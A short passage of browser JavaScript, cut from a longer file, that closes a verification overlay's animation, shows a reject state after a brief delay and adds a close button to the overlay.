        cancelAnimationFrame(verifyAnimFrame);
        // Add minimal delay for smooth transition
        setTimeout(() => {
          showVerifyReject();
        }, 150);
      }
    });
    overlayContent.prepend(closeBtn);
  }
});
